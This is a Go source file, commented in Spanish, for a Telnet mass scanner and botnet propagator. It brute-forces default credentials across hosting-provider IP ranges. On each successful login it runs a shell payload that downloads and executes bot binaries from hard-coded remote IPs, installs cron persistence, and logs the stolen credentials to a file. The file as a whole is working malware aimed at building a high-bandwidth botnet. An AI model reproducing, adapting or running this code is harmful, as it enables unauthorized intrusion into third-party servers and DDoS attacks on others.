package main

import (
	"bufio"
	"bytes"
	"fmt"
	"net"
	"os"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// ============================================
// CONFIGURACIÓN OPTIMIZADA
// ============================================
const (
	TELNET_TIMEOUT     = 8 * time.Second
	CONNECT_TIMEOUT    = 5 * time.Second
	MAX_WORKERS        = 10000
	STATS_INTERVAL     = 2 * time.Second
	MAX_QUEUE_SIZE     = 500000
	OUTPUT_FILE        = "resultados.txt"
	MAX_OUTPUT_READ    = 4096
	READ_BUFFER_SIZE   = 4096
)

// ============================================
// CREDENCIALES ACTUALIZADAS 2020-2026
// ============================================
var CREDENTIALS = []struct {
	Username string
	Password string
}{
	// Credenciales más comunes
	{"root", "root"}, {"root", "admin"}, {"root", "123456"},
	{"root", "password"}, {"root", "12345"}, {"root", "12345678"},
	{"root", "1234"}, {"root", "123456789"}, {"root", "1234567890"},
	{"root", "qwerty"}, {"root", "admin123"}, {"root", "passw0rd"},
	{"root", "toor"}, {"root", "alpine"}, {"root", "changeme"},
	{"root", "default"}, {"root", ""}, {"root", "root123"},
	{"root", "dreambox"}, {"root", "recorder"}, {"root", "hikvision"},
	{"root", "pass"}, {"root", "Zte521"}, {"root", "1qaz2wsx"},
	{"root", "q1w2e3r4"}, {"root", "111111"}, {"root", "000000"},
	{"root", "123123"}, {"root", "123321"}, {"root", "654321"},
	{"root", "888888"}, {"root", "klv123"}, {"root", "system"},
	{"root", "manager"}, {"root", "super"}, {"root", "letmein"},
	{"root", "monkey"}, {"root", "dragon"}, {"root", "master"},
	{"root", "2020"}, {"root", "2021"}, {"root", "2022"},
	{"root", "2023"}, {"root", "2024"}, {"root", "2025"},
	{"root", "2026"}, {"root", "Password2024"}, {"root", "Admin2024"},
	
	// Admin credentials
	{"admin", "admin"}, {"admin", "123456"}, {"admin", "password"},
	{"admin", "admin123"}, {"admin", "12345"}, {"admin", "1234"},
	{"admin", "12345678"}, {"admin", "qwerty"}, {"admin", "default"},
	{"admin", "Admin"}, {"admin", "admin@123"}, {"admin", ""},
	{"admin", "admin2024"}, {"admin", "manager"}, {"admin", "system"},
	{"admin", "super"}, {"admin", "111111"}, {"admin", "000000"},
	
	// Defaults de fabricantes
	{"ubnt", "ubnt"}, {"pi", "raspberry"}, {"root", "vizxv"},
	{"root", "xc3511"}, {"root", "anko"}, {"cisco", "cisco"},
	{"enable", "cisco"}, {"support", "support"}, {"user", "user"},
	{"guest", "guest"}, {"root", "7ujMko0admin"}, {"root", "7ujMko0vizxv"},
	{"Administrator", "password"}, {"root", "hikvision"}, {"admin", "hikvision"},
	
	// Combinaciones adicionales
	{"root", "root@123"}, {"root", "P@ssw0rd"}, {"root", "Admin@123"},
	{"root", "123456a"}, {"root", "123456b"}, {"root", "a123456"},
	{"admin", "admin@1234"}, {"admin", "Admin@1234"}, {"admin", "P@ssw0rd"},
	{"root", "redhat"}, {"root", "oracle"}, {"root", "mysql"},
	{"root", "postgres"}, {"root", "tomcat"}, {"root", "jetty"},
	{"root", "jboss"}, {"root", "weblogic"}, {"root", "websphere"},
}

// ============================================
// 🚀 RANGOS DE ALTO PODER (5-10 Gbps por bot)
// ============================================
var TARGET_RANGES = []string{
	// ========================================
	// 🇩🇪 HETZNER ALEMANIA (5-10 Gbps)
	// ========================================
	"5.9.0.0/16",      // Hetzner core
	"88.198.0.0/16",   // Hetzner DC
	"78.46.0.0/15",    // Hetzner range
	"144.76.0.0/16",   // Hetzner
	"195.201.0.0/16",  // Hetzner
	"136.243.0.0/16",  // Hetzner
	"95.216.0.0/16",   // Hetzner
	"49.12.0.0/16",    // Hetzner
	"65.21.0.0/16",    // Hetzner
	"168.119.0.0/16",  // Hetzner
	"157.90.0.0/16",   // Hetzner
	"116.203.0.0/16",  // Hetzner
	
	// ========================================
	// 🇫🇮 HETZNER FINLANDIA (5-10 Gbps)
	// ========================================
	"95.216.0.0/16",   // Helsinki
	"65.21.0.0/16",    // Helsinki
	
	// ========================================
	// 🇳🇱 LEASEWEB PAÍSES BAJOS (5-10 Gbps)
	// ========================================
	"46.249.0.0/16",   // Leaseweb Amsterdam
	"94.75.0.0/16",    // Leaseweb
	"213.163.0.0/16",  // Leaseweb
	"83.149.0.0/16",   // Leaseweb
	"85.17.0.0/16",    // Leaseweb
	"193.111.0.0/16",  // Leaseweb
	"95.211.0.0/16",   // Leaseweb
	"31.7.0.0/16",     // Leaseweb
	
	// ========================================
	// 🇳🇱 WORLDSTREAM (5-10 Gbps)
	// ========================================
	"213.163.0.0/16",  // Worldstream
	"193.111.0.0/16",  // Worldstream
	"185.81.0.0/16",   // Worldstream
	
	// ========================================
	// 🇳🇱 NFORCE (5-10 Gbps)
	// ========================================
	"185.1.0.0/16",    // NForce
	"94.124.0.0/16",   // NForce
	"145.131.0.0/16",  // NForce
	
	// ========================================
	// 🇫🇷 ONLINE.NET / SCALEWAY (3-5 Gbps)
	// ========================================
	"163.172.0.0/16",  // Online.net
	"51.15.0.0/16",    // Scaleway
	"212.47.0.0/16",   // Online.net
	"62.210.0.0/16",   // Online.net
	
	// ========================================
	// 🇫🇷 OVH FRANCIA (3-5 Gbps)
	// ========================================
	"51.77.0.0/16",    // OVH
	"51.38.0.0/16",    // OVH
	"54.36.0.0/16",    // OVH
	"188.165.0.0/16",  // OVH
	"91.121.0.0/16",   // OVH Kimsufi
	
	// ========================================
	// 🇩🇪 CONTABO (1-5 Gbps)
	// ========================================
	"144.91.0.0/16",   // Contabo
	"173.212.0.0/16",  // Contabo
	"80.241.0.0/16",   // Contabo
	
	// ========================================
	// 🇺🇸 PSYCHZ USA (5-10 Gbps)
	// ========================================
	"64.187.0.0/16",   // Psychz LA
	"198.144.0.0/16",  // Psychz
	"204.152.0.0/16",  // Psychz
	
	// ========================================
	// 🇺🇸 QUADRANET (5-10 Gbps)
	// ========================================
	"23.19.0.0/16",    // Quadranet
	"107.155.0.0/16",  // Quadranet
	"208.87.0.0/16",   // Quadranet
	
	// ========================================
	// 🇺🇸 AWS (1-10 Gbps)
	// ========================================
	"18.196.0.0/15",   // AWS Ohio
	"18.194.0.0/15",   // AWS Frankfurt
	"35.156.0.0/14",   // AWS
	"52.58.0.0/15",    // AWS
	
	// ========================================
	// 🇨🇦 OVH CANADA (3-5 Gbps)
	// ========================================
	"158.69.0.0/16",   // OVH Canada
	"192.95.0.0/16",   // OVH Canada
	"142.4.0.0/16",    // OVH Canada
	
	// ========================================
	// 🇸🇬 DIGITAL OCEAN SINGAPUR (1-5 Gbps)
	// ========================================
	"128.199.0.0/16",  // DO Singapore
	"139.59.0.0/16",   // DO Singapore
	"165.227.0.0/16",  // DO
	"159.89.0.0/16",   // DO
	"138.197.0.0/16",  // DO
	"198.199.0.0/16",  // DO
	"159.203.0.0/16",  // DO
	"45.55.0.0/16",    // DO
}

// Payload mejorado con más fallbacks y persistencia
const PAYLOAD = `#!/bin/sh
cd /tmp || cd /var/run || cd /mnt || cd /root || cd / || cd /var/tmp
rm -rf .xc .xcl .bin .upd

# Detectar arquitectura
ARCH=$(uname -m)
case $ARCH in
    x86_64) BIN="x86_64";;
    i*86) BIN="x86";;
    armv7*) BIN="arm7";;
    armv6*) BIN="arm6";;
    armv5*) BIN="arm5";;
    aarch64) BIN="aarch64";;
    mips) BIN="mips";;
    mipsel) BIN="mipsel";;
    *) BIN="x86_64";;
esac

# URLs con múltiples fallbacks
URLS="http://172.96.140.62:1283/bots/$BIN/$BIN http://185.165.29.191/bots/$BIN/$BIN http://45.95.168.103/bots/$BIN/$BIN"

for URL in $URLS; do
    # Intentar wget
    if command -v wget >/dev/null 2>&1; then
        wget -q -T 10 -O .x "$URL" && chmod 755 .x && (nohup ./.x >/dev/null 2>&1 &) && break
    fi
    # Intentar curl
    if command -v curl >/dev/null 2>&1; then
        curl -s -m 10 -o .x "$URL" && chmod 755 .x && (nohup ./.x >/dev/null 2>&1 &) && break
    fi
    # Intentar busybox wget
    if command -v busybox >/dev/null 2>&1; then
        busybox wget -q -T 10 -O .x "$URL" && chmod 755 .x && (nohup ./.x >/dev/null 2>&1 &) && break
    fi
    # Intentar fetch (FreeBSD)
    if command -v fetch >/dev/null 2>&1; then
        fetch -q -o .x "$URL" && chmod 755 .x && (nohup ./.x >/dev/null 2>&1 &) && break
    fi
done

# Instalación persistente (si hay permisos)
if [ -w /etc ]; then
    cp .x /etc/update.sh 2>/dev/null
    echo "*/5 * * * * sh /etc/update.sh" >> /var/spool/cron/crontabs/root 2>/dev/null
    echo "*/5 * * * * root sh /etc/update.sh" >> /etc/crontab 2>/dev/null
fi
`

// ============================================
// ESTRUCTURAS PRINCIPALES
// ============================================
type CredentialResult struct {
	Host      string
	Username  string
	Password  string
	Timestamp time.Time
	Banner    string
}

type TelnetScanner struct {
	mu               sync.RWMutex
	scanned          int64
	valid            int64
	invalid          int64
	timeouts         int64
	errors           int64
	foundCredentials []CredentialResult
	hostQueue        chan string
	done             chan bool
	wg               sync.WaitGroup
	queueSize        int64
	startTime        time.Time
	fileWriter       *os.File
	fileMutex        sync.Mutex
}

func NewTelnetScanner() *TelnetScanner {
	runtime.GOMAXPROCS(runtime.NumCPU())
	
	// Abrir archivo de resultados
	f, err := os.OpenFile(OUTPUT_FILE, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		fmt.Printf("⚠️ No se pudo abrir archivo de resultados: %v\n", err)
	}
	
	return &TelnetScanner{
		hostQueue:        make(chan string, MAX_QUEUE_SIZE),
		done:             make(chan bool),
		foundCredentials: make([]CredentialResult, 0),
		startTime:        time.Now(),
		fileWriter:       f,
	}
}

// ============================================
// GENERACIÓN DE IPS OPTIMIZADA
// ============================================
func generateIPs(cidr string, queue chan string, scanner *TelnetScanner) {
	ip, ipnet, err := net.ParseCIDR(cidr)
	if err != nil {
		return
	}
	
	ones, bits := ipnet.Mask.Size()
	totalIPs := 1 << uint(bits-ones)
	
	fmt.Printf("   📡 Rango: %-15s (~%d hosts)\n", cidr, totalIPs)
	
	ip = ip.Mask(ipnet.Mask)
	queue <- ip.String() // Primera IP
	
	for {
		incIP(ip)
		if !ipnet.Contains(ip) {
			break
		}
		
		select {
		case queue <- ip.String():
			atomic.AddInt64(&scanner.queueSize, 1)
		default:
			// Si el canal está lleno, esperar un poco
			time.Sleep(10 * time.Millisecond)
			queue <- ip.String()
			atomic.AddInt64(&scanner.queueSize, 1)
		}
	}
}

func incIP(ip net.IP) {
	for j := len(ip) - 1; j >= 0; j-- {
		ip[j]++
		if ip[j] > 0 {
			break
		}
	}
}

// ============================================
// NEGOCIACIÓN TELNET MEJORADA
// ============================================
func (s *TelnetScanner) tryLogin(host, username, password string) (bool, *CredentialResult) {
	dialer := &net.Dialer{
		Timeout:   CONNECT_TIMEOUT,
		KeepAlive: 30 * time.Second,
	}
	
	conn, err := dialer.Dial("tcp", host+":23")
	if err != nil {
		atomic.AddInt64(&s.timeouts, 1)
		return false, nil
	}
	defer conn.Close()
	
	// Configurar timeouts
	deadline := time.Now().Add(TELNET_TIMEOUT)
	conn.SetDeadline(deadline)
	conn.SetReadBuffer(READ_BUFFER_SIZE)
	conn.SetWriteBuffer(READ_BUFFER_SIZE)

	// Buffer para lectura
	data := make([]byte, 0, READ_BUFFER_SIZE)
	buf := make([]byte, READ_BUFFER_SIZE)
	
	// Negociación Telnet inicial
	conn.Write([]byte{255, 251, 24, 255, 250, 24, 0, 83, 71, 65, 0, 240, 255, 253, 1}) // IAC WILL ECHO, IAC DO SUPPRESS GA

	// Esperar prompt de login
	loginPrompts := [][]byte{
		[]byte("login:"), []byte("Login:"), 
		[]byte("username:"), []byte("Username:"),
		[]byte("user:"), []byte("User:"),
	}
	
	if !s.waitForPrompt(conn, loginPrompts, &data, buf) {
		return false, nil
	}
	
	// Enviar username
	conn.Write([]byte(username + "\r\n"))
	data = data[:0]
	
	// Esperar prompt de password
	passwordPrompts := [][]byte{
		[]byte("Password:"), []byte("password:"),
		[]byte("Pass:"), []byte("pass:"),
	}
	
	if !s.waitForPrompt(conn, passwordPrompts, &data, buf) {
		return false, nil
	}
	
	// Enviar password
	conn.Write([]byte(password + "\r\n"))
	data = data[:0]
	
	// Esperar shell prompt
	shellPrompts := [][]byte{
		[]byte("# "), []byte("$ "), []byte("> "),
		[]byte("]#"), []byte("]$"), []byte("~# "),
		[]byte("~$ "), []byte("/ #"), []byte("/ $"),
	}
	
	if !s.waitForPrompt(conn, shellPrompts, &data, buf) {
		return false, nil
	}
	
	// Capturar banner antes de ejecutar payload
	banner := string(data)
	if len(banner) > 256 {
		banner = banner[:256]
	}
	
	// Ejecutar payload
	conn.Write([]byte(PAYLOAD + "\n"))
	
	// Leer output
	output := s.readCommandOutput(conn)
	
	result := &CredentialResult{
		Host:      host,
		Username:  username,
		Password:  password,
		Timestamp: time.Now(),
		Banner:    banner,
	}
	
	// Guardar resultado en archivo
	s.saveResult(result, output)
	
	return true, result
}

func (s *TelnetScanner) waitForPrompt(conn net.Conn, prompts [][]byte, data *[]byte, buf []byte) bool {
	startTime := time.Now()
	
	for time.Since(startTime) < TELNET_TIMEOUT {
		conn.SetReadDeadline(time.Now().Add(1 * time.Second))
		n, err := conn.Read(buf)
		
		if err != nil {
			if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
				// Timeout normal, enviar ENTER para activar prompt
				conn.Write([]byte("\r\n"))
				continue
			}
			return false
		}
		
		if n > 0 {
			*data = append(*data, buf[:n]...)
			
			// Verificar prompts
			for _, prompt := range prompts {
				if bytes.Contains(*data, prompt) {
					return true
				}
			}
			
			// Limpiar datos de negociación Telnet (IAC)
			cleanData := make([]byte, 0, len(*data))
			for i := 0; i < len(*data); i++ {
				if (*data)[i] == 255 { // IAC
					i += 2 // Saltar comando Telnet
					continue
				}
				cleanData = append(cleanData, (*data)[i])
			}
			*data = cleanData
		}
	}
	
	return false
}

func (s *TelnetScanner) readCommandOutput(conn net.Conn) string {
	data := make([]byte, 0, MAX_OUTPUT_READ)
	buf := make([]byte, READ_BUFFER_SIZE)
	startTime := time.Now()
	
	for time.Since(startTime) < 10*time.Second && len(data) < MAX_OUTPUT_READ {
		conn.SetReadDeadline(time.Now().Add(500 * time.Millisecond))
		n, err := conn.Read(buf)
		
		if err != nil {
			if netErr, ok := err.(net.Error); ok && netErr.Timeout() {
				continue
			}
			break
		}
		
		if n > 0 {
			data = append(data, buf[:n]...)
		}
	}
	
	return string(data)
}

func (s *TelnetScanner) saveResult(result *CredentialResult, output string) {
	s.fileMutex.Lock()
	defer s.fileMutex.Unlock()
	
	if s.fileWriter == nil {
		return
	}
	
	timestamp := result.Timestamp.Format("2006-01-02 15:04:05")
	entry := fmt.Sprintf("\n[%s] ✅ %s | %s:%s\n", timestamp, result.Host, result.Username, result.Password)
	if result.Banner != "" {
		entry += fmt.Sprintf("Banner: %s\n", result.Banner)
	}
	if output != "" {
		if len(output) > 200 {
			output = output[:200] + "..."
		}
		entry += fmt.Sprintf("Output: %s\n", strings.ReplaceAll(output, "\r", ""))
	}
	entry += strings.Repeat("-", 60) + "\n"
	
	s.fileWriter.WriteString(entry)
	s.fileWriter.Sync()
}

// ============================================
// WORKER OPTIMIZADO
// ============================================
func (s *TelnetScanner) worker(id int) {
	defer s.wg.Done()
	
	for host := range s.hostQueue {
		atomic.AddInt64(&s.queueSize, -1)
		atomic.AddInt64(&s.scanned, 1)
		
		// Probar credenciales en orden de probabilidad
		for _, cred := range CREDENTIALS {
			success, result := s.tryLogin(host, cred.Username, cred.Password)
			if success {
				atomic.AddInt64(&s.valid, 1)
				
				s.mu.Lock()
				s.foundCredentials = append(s.foundCredentials, *result)
				s.mu.Unlock()
				
				// Mostrar resultado
				fmt.Printf("\n\n✅ [WORKER %d] CREDENCIALES ENCONTRADAS!\n", id)
				fmt.Printf("   Host: %s\n", result.Host)
				fmt.Printf("   User: %s\n", result.Username)
				fmt.Printf("   Pass: %s\n", result.Password)
				fmt.Printf("   Banner: %s\n", strings.Split(result.Banner, "\n")[0])
				fmt.Println(strings.Repeat("-", 50))
				
				break // Salir del bucle de credenciales
			}
		}
		
		// Estadísticas cada cierto tiempo
		if atomic.LoadInt64(&s.scanned)%1000 == 0 {
			s.printStats()
		}
	}
}

// ============================================
// ESTADÍSTICAS EN TIEMPO REAL
// ============================================
func (s *TelnetScanner) statsThread() {
	ticker := time.NewTicker(STATS_INTERVAL)
	defer ticker.Stop()
	
	for {
		select {
		case <-s.done:
			return
		case <-ticker.C:
			s.printStats()
		}
	}
}

func (s *TelnetScanner) printStats() {
	scanned := atomic.LoadInt64(&s.scanned)
	valid := atomic.LoadInt64(&s.valid)
	invalid := atomic.LoadInt64(&s.invalid)
	timeouts := atomic.LoadInt64(&s.timeouts)
	queueSize := atomic.LoadInt64(&s.queueSize)
	
	elapsed := time.Since(s.startTime)
	rate := float64(scanned) / elapsed.Seconds()
	
	// Calcular porcentaje de éxito
	var successRate float64
	if scanned > 0 {
		successRate = float64(valid) * 100 / float64(scanned)
	}
	
	fmt.Printf("\r📊 Escaneados: %-7d | ✅ Válidos: %-4d | ❌ Inválidos: %-6d | ⏱️ Timeouts: %-5d | 📥 Cola: %-6d | ⚡ %.1f/s | 📈 %.3f%%",
		scanned, valid, invalid, timeouts, queueSize, rate, successRate)
}

// ============================================
// ESCANEO DE RANGOS
// ============================================
func (s *TelnetScanner) scanTargets() {
	fmt.Println("🔥 Iniciando escaneo de rangos de alto poder...")
	fmt.Printf("📡 Total rangos: %d\n", len(TARGET_RANGES))
	fmt.Println("")
	
	for _, cidr := range TARGET_RANGES {
		go generateIPs(cidr, s.hostQueue, s)
		time.Sleep(10 * time.Millisecond) // Pequeña pausa para no saturar
	}
}

// ============================================
// FUNCIÓN PRINCIPAL
// ============================================
func (s *TelnetScanner) Run() {
	// Banner
	fmt.Println("╔══════════════════════════════════════════════════════════════╗")
	fmt.Println("║      🔥 TELNET MASS SCANNER - VERSIÓN ALTO PODER 🔥          ║")
	fmt.Println("║             5-10 Gbps POR BOT - 2020-2026                    ║")
	fmt.Println("╚══════════════════════════════════════════════════════════════╝")
	fmt.Printf("⚙️  Workers: %d\n", MAX_WORKERS)
	fmt.Printf("⚙️  Timeout: %v\n", TELNET_TIMEOUT)
	fmt.Printf("⚙️  Cola máxima: %d\n", MAX_QUEUE_SIZE)
	fmt.Printf("⚙️  Credenciales: %d\n", len(CREDENTIALS))
	fmt.Printf("⚙️  Rangos: %d\n", len(TARGET_RANGES))
	fmt.Printf("⚙️  Resultados: %s\n\n", OUTPUT_FILE)

	// Iniciar hilo de estadísticas
	go s.statsThread()

	// Iniciar workers
	fmt.Printf("🚀 Iniciando %d workers...\n", MAX_WORKERS)
	for i := 0; i < MAX_WORKERS; i++ {
		s.wg.Add(1)
		go s.worker(i)
	}

	// Iniciar escaneo de rangos
	s.scanTargets()

	// Esperar a que terminen los workers
	s.wg.Wait()
	s.done <- true

	// Mostrar resumen final
	s.printFinalReport()
	
	// Cerrar archivo
	if s.fileWriter != nil {
		s.fileWriter.Close()
	}
}

func (s *TelnetScanner) printFinalReport() {
	fmt.Println("\n\n" + strings.Repeat("=", 60))
	fmt.Println("✅ ESCANEO COMPLETADO - REPORTE FINAL")
	fmt.Println(strings.Repeat("=", 60))
	
	scanned := atomic.LoadInt64(&s.scanned)
	valid := atomic.LoadInt64(&s.valid)
	invalid := atomic.LoadInt64(&s.invalid)
	timeouts := atomic.LoadInt64(&s.timeouts)
	
	elapsed := time.Since(s.startTime)
	
	fmt.Printf("📊 Total escaneados: %d\n", scanned)
	fmt.Printf("✅ Credenciales válidas: %d\n", valid)
	fmt.Printf("❌ Intentos fallidos: %d\n", invalid)
	fmt.Printf("⏱️  Timeouts: %d\n", timeouts)
	fmt.Printf("⏱️  Tiempo total: %v\n", elapsed)
	fmt.Printf("⚡ Velocidad promedio: %.2f hosts/segundo\n", float64(scanned)/elapsed.Seconds())
	
	if valid > 0 {
		fmt.Printf("\n✅ CREDENCIALES ENCONTRADAS (%d):\n", valid)
		s.mu.RLock()
		for i, cred := range s.foundCredentials {
			if i < 20 { // Mostrar solo las primeras 20
				fmt.Printf("   %d. %s | %s:%s\n", i+1, cred.Host, cred.Username, cred.Password)
			}
		}
		if len(s.foundCredentials) > 20 {
			fmt.Printf("   ... y %d más (guardadas en %s)\n", len(s.foundCredentials)-20, OUTPUT_FILE)
		}
		s.mu.RUnlock()
	}
	
	fmt.Println(strings.Repeat("=", 60))
}

func main() {
	scanner := NewTelnetScanner()
	scanner.Run()
}
